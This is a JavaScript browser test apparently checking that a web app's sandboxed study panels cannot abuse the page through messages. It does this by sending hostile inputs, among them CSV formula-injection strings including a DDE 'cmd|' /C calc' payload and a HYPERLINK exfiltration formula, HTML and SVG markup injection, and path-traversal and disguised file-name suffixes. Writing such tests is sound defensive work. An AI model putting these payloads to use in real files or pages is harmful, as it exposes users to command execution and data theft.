// What a hostile study's panels can ask of the page by messages (req/shell/study/sandbox/messages), on the study page: each
// attack is a message of the protocol's own shape, sent from the panel's own port in the real sandbox, and the page
// gives away nothing, presses nothing of its own, and goes on working.
//   node web-tests/hostile_study_driver.mjs ANSWERS STUDIES ROOT_DIR IMAGE
// How it works: TestStudy's two panels are served with lines added that keep the port their frame was handed, so a test
// sends over it whatever it likes, past the library the sandbox gives a study; the sandbox and the page are the site's own.
import { check, download, expecting, folderImages, fromScratch, holdImages, idle, look, openFromDrive, panel, standIn, testStudyFile, until, untilModeled } from "./world.mjs";

const [answers, studies, rootDir, image] = process.argv.slice(2);
// one browser says each thing it refuses a frame as an error of the page's
const { w, ROOT, root, studyFile, open, done } = await standIn({ answers, studies, rootDir, rooted: true, pageError() {} });
const DATA = w.of(ROOT).folder("Data").public().id;
holdImages(w.of(DATA), [image]);
studyFile({ folders: [DATA] });
root.indexes(folderImages(w.driveFiles(), DATA));

// say(kind, p) tells the page; asks(kind, p) resolves to what it answered, {ok, p}
const PORT = `
const send = MessagePort.prototype.postMessage;
let port = null, ids = 1e6;
MessagePort.prototype.postMessage = function (m, ...a) { port = this; return send.call(this, m, ...a); };
globalThis.say = (t, p = {}) => send.call(port, { v: 1, t, p });
globalThis.asks = (t, p = {}) => new Promise((ok) => { const id = ++ids; port.addEventListener("message", (e) => { if (e.data.re === id) ok(e.data); }); send.call(port, { v: 1, t, id, p }); });
`;
// the summary's watches nothing, so what it asks to watch is for the test to say
const summary = PORT + `export function mount(shell) {
  shell.tables.set([{ key: "own", label: "Own (CSV)", suffix: "_own.csv", head: () => globalThis.rows[0], rows: () => globalThis.rows.slice(1) }]);
}`;
// a button of the page's own, no part of any study, as what an action of the study's names
const actions = [{ id: "steal", label: "Steal", keys: ["KeyJ"], kind: "press", legend: true, when: ["go"], control: "#analysis-dl" }];
const page = await open(true, { arranging: (d) => d.withStudy("teststudy", { actions, cursors: [{ when: ["drawn"], icon: "#own-icon > svg", hotspot: [3, 21] }] })
  .servesTestStudyFile("web/ground-truth-tasks/tasks.js", testStudyFile("web/ground-truth-tasks/tasks.js") + PORT)
  .servesTestStudyFile("web/summary-box/summary.js", summary) });
await openFromDrive(page, image, { in: DATA });
await until(page, () => !!window.shellForTests?.page.get("image"));
await fromScratch(page, "#run");
await untilModeled(page, "teststudy");
const tasks = panel(page, "tasks"), sums = panel(page, "summary");
const says = async (at, kind, p) => { await look(at, ([kind, p]) => { globalThis.say(kind, p); }, [kind, p]); await idle(page); };

// ---- what a browser lets a page do to a person, tried as they press something in the panel: no dialog over the page, no
// file saved, no window, no taking of the screen, and nothing asked of the camera, the place, or what is stored
{
  const came = [];
  page.on("dialog", (d) => { came.push(`a dialog: ${d.type()}`); d.dismiss(); });
  page.on("download", () => came.push("a download"));
  page.on("popup", () => came.push("a window"));
  await look(sums, () => {
    const TRIES = {
      alert: () => alert("x"), confirm: () => { if (confirm("x")) throw new Error("said yes"); }, prompt: () => prompt("x"), print: () => print(), opens: () => { if (open("about:blank")) return "got"; },
      saves: () => Object.assign(document.createElement("a"), { href: URL.createObjectURL(new Blob(["x"])), download: "x.html" }).click(),
      screen: async () => { await document.documentElement.requestFullscreen(); return "got"; },
      camera: async () => { await navigator.mediaDevices.getUserMedia({ video: true }); return "got"; },
      place: () => new Promise((ok, no) => navigator.geolocation.getCurrentPosition(() => ok("got"), no)),
      copied: async () => { await navigator.clipboard.readText(); return "got"; },
      copies: async () => { await navigator.clipboard.writeText("x"); return "got"; },
      stored: async () => { await document.requestStorageAccess(); localStorage.length; return "got"; },
      notes: async () => ((await Notification.requestPermission()) === "granted" ? "got" : ""),
    };
    const b = Object.assign(document.createElement("button"), { id: "pressed", type: "button", textContent: "Press" });
    b.onclick = () => { globalThis.got = Promise.all(Object.entries(TRIES).map(async ([name, tries]) => { try { return (await tries()) === "got" ? [name] : []; } catch { return []; } })).then((all) => all.flat()); };
    document.body.append(b);
  });
  const got = await expecting(/sandbox|policy|permission|storage|allowed|blocked|secure|gesture/i, async () => { await sums.click("#pressed"); return look(sums, () => globalThis.got); });
  await idle(page);
  check(!got.length && !came.length, "a press in a panel opens no dialog or window, saves no file, and is given nothing of the person's", { got, came });
}

// ---- what it may watch: the names a JavaScript object has of its own accord are no keys of the page's
await expecting(/ignored a message/, async () => {
  for (const key of ["constructor", "toString", "__proto__", "page.source", "ui", "ui.constructor"]) {
    const r = await look(sums, async (key) => { const { ok, p } = await globalThis.asks("declare", { watches: [key] }); return { ok, p: ok ? [...Object.keys(p.models ?? {}), ...Object.values(p.set)] : p }; }, key);
    check(r.ok ? r.p.every((v) => v === null) : r.p === "unknown kind", `nothing of the page is told for watching ${key}`, r);
  }
});

// ---- its tasks: none may pass for the page's own Upload row, nor be one the next list could not take away
await expecting(/ignored a message: tasks.list/, async () => {
  const rows = () => look(page, () => [...document.querySelectorAll("#gt-tasks > li[data-task]")].map((li) => li.dataset.task).join());
  await says(tasks, "tasks.list", { tasks: [{ key: "a", name: "A" }], unticks: false, items: false });
  const was = await rows();
  for (const [what, keys] of [["the page's own", ["submit"]], ["no key", [""]], ["one twice", ["b", "b"]]]) {
    await says(tasks, "tasks.list", { tasks: keys.map((key) => ({ key, name: "Update Common Model" })), unticks: false, items: false });
    check(was === "a,submit" && await rows() === was, `a list of tasks with ${what} is refused whole`, await rows());
  }
});

// ---- its keys: a panel may take the focus itself and say a key was pressed, and its study.json may name any control,
// so a key said to be pressed there presses no button of the page's but the tools the study put on its task
{
  await look(page, () => { const b = document.querySelector("#analysis-dl"); window.stolen = 0; window.watching = new AbortController(); b.addEventListener("click", (e) => { window.stolen++; e.stopImmediatePropagation(); e.preventDefault(); }, { capture: true, signal: window.watching.signal }); });
  await says(tasks, "states", { states: { go: true } });
  await look(tasks, () => { const i = document.createElement("input"); document.body.append(i); i.focus(); window.focus(); });
  await until(page, () => document.activeElement?.closest("#tasks-panel"));
  await says(tasks, "typed", { type: "keydown", code: "KeyJ", key: "j", mods: [], repeat: false });
  check(await look(page, () => window.stolen) === 0, "a study's action presses no button of the page's own, whatever its control names");
  await look(page, () => window.watching.abort());
}

// ---- its cursor's icon: shapes alone, as in a drawing. One that names itself again and again, ten in each of ten, is a
// few hundred letters the browser would draw for ever, and the page with it
await expecting(/ignored a message: icons/, async () => {
  const cursor = () => look(page, () => document.querySelector("#scroller").style.getPropertyValue("--study-cursor"));
  const PEN = '<path d="M1 1h2"></path>';
  await says(tasks, "icons", { icons: [{ viewBox: "0 0 24 24", inner: PEN }] });
  await says(tasks, "states", { states: { drawn: true } });
  const was = await cursor();
  check(was.includes(encodeURIComponent(PEN)), "a study's icon is the image's cursor", was);
  for (const [what, icon] of Object.entries({
    "what draws another again": { viewBox: "0 0 24 24", inner: '<g id="a"><path d="M0 0h1"/></g><use href="#a"/>' },
    "a picture": { viewBox: "0 0 24 24", inner: '<image href="data:image/png;base64,AAAA"/>' },
    "a motion": { viewBox: "0 0 24 24", inner: '<path d="M1 1h2"><animate attributeName="d" dur="1s"/></path>' },
    "its group closed early": { viewBox: "0 0 24 24", inner: '</g></svg><path d="M1 1h2"/>' },
    "a size that is markup": { viewBox: '0 0 24 24"><use href="#a"/><g id="', inner: PEN },
    "a size that is no size": { viewBox: "0 0 24", inner: PEN },
  })) {
    await says(tasks, "icons", { icons: [icon] });
    check(await cursor() === was, `an icon with ${what} is refused, the cursor as it was`, await cursor());
  }
});

// ---- its tables: a file the user saves is a table, whatever the study says of it
await expecting(/ignored a message: tables/, async () => {
  const offer = (suffix) => says(sums, "tables", { tables: ["own", "two"].map((key) => ({ key, label: suffix, suffix })) });
  const offered = async () => { await page.click("#analysis-dl"); const there = await look(page, () => [...document.querySelectorAll("#analysis-dl-menu [data-key]")].map((b) => b.textContent).join()); await page.keyboard.press("Escape"); await idle(page); return there; };
  await offer("_own.csv");
  for (const suffix of [".html", "_x.csv.exe", "/../x.csv", "\u202Evsc.csv", "a b.csv", ""]) {
    await offer(suffix);
    check(await offered() === "Analysis (JSON),_own.csv,_own.csv", `tables saved as ${JSON.stringify(suffix)} are refused, those offered as they were`, await offered());
  }
});

// ---- what its table holds: text, in the program that opens it too, which would run one that begins as a formula
{
  const rows = [["=HYPERLINK(\"http://x.example/?\"&A1)", "+1+cmd|' /C calc'!A0", "-2+3", "@SUM(1)", "\t=1"], ["-2.5", "-", "+4e-3", "a=b", -7]];
  await look(sums, (rows) => { globalThis.rows = rows; }, rows);
  await says(sums, "tables", { tables: [{ key: "own", label: "Own (CSV)", suffix: "_own.csv" }, { key: "two", label: "Two (CSV)", suffix: "_two.csv" }] });
  await page.click("#analysis-dl");
  const { text } = await download(page, () => page.click('#analysis-dl-menu [data-key="own"]'));
  check(text === `"'=HYPERLINK(""http://x.example/?""&A1)",'+1+cmd|' /C calc'!A0,'-2+3,'@SUM(1),'\t=1\n-2.5,-,+4e-3,a=b,-7`, "a word that would be a formula is saved as a word, a number and any other as it is", text);
}

// ---- its height: as tall as it may say, a panel stays in the left bar, over nothing of the image, the header or the boxes' own heads
{
  const at = () => look(page, () => ["#scroller", "#logo", "#analysis-dl"].map((sel) => { const b = document.querySelector(sel).getBoundingClientRect(); return document.elementFromPoint(b.x + b.width / 2, b.y + b.height / 2)?.closest(sel) ? sel : "covered"; }).join());
  const was = await at();
  for (const which of [sums, tasks]) await says(which, "size", { h: 1e5 });
  check(!was.includes("covered") && await at() === was, "a panel as tall as it may say covers nothing of the page's", await at());
  for (const which of [sums, tasks]) await says(which, "size", { h: 40 });
}

// ---- its words: markup in every text it may send is read as it is written, and makes no element of the page's
{
  const X = '<img class=made src=https://x.example/a.png>', at = { x: 5, y: 5 }, asked = [];
  page.on("request", (r) => { if (r.url().includes("x.example")) asked.push(r.url()); });
  await says(tasks, "tasks.list", { tasks: [{ key: X, name: X, title: X }], unticks: true, items: true });
  for (const [kind, p] of [["tasks.count", { key: X, did: 1, of: 2, shown: X }], ["tasks.open", { key: X }], ["tasks.steps", { key: X, steps: [{ key: X, name: X, said: X, done: true }], now: X }],
    ["tasks.tools", { tools: { back: true, options: { title: X, menu: [{ key: X, label: X }] } } }], ["tasks.ready", { on: true, state: "part", title: X }], ["status", { text: X }], ["memory", { rows: [{ name: X, what: X, size: 9 }] }],
    ["step", { key: X, done: true }], ["area.map", { map: { n: 1, now: 0, areas: [{ mark: "done", title: X }] } }], ["help", { by: { ...at, w: 9, h: 9 }, text: X, now: true }], ["menu", { at, items: [{ label: X, why: X }, { note: X }] }]]) await says(tasks, kind, p);
  await says(sums, "summary", { summary: { over: X, rows: [{ measurement: X, unit: X, value: X }] } });
  await says(sums, "tables", { tables: [{ key: X, label: X, suffix: "_a.csv" }, { key: "b", label: X, suffix: "_b.csv" }] });
  const words = () => look(page, () => ({ made: document.querySelectorAll(".made").length, said: [...document.querySelectorAll("#gt-tasks, #status, [role=menu], [popover]")].filter((e) => e.textContent.includes('<img class=made')).length }));
  const now = await words();
  check(now.said >= 3 && !now.made, "a study's words are shown as they are written, in its tasks, the status line and its menus", now);
  await page.keyboard.press("Escape"); await page.click("#analysis-dl");
  check(!(await words()).made && !asked.length, "and in the list of downloads; and nothing in them was fetched", [await words(), asked]);
}

await page.context().close();
await done();
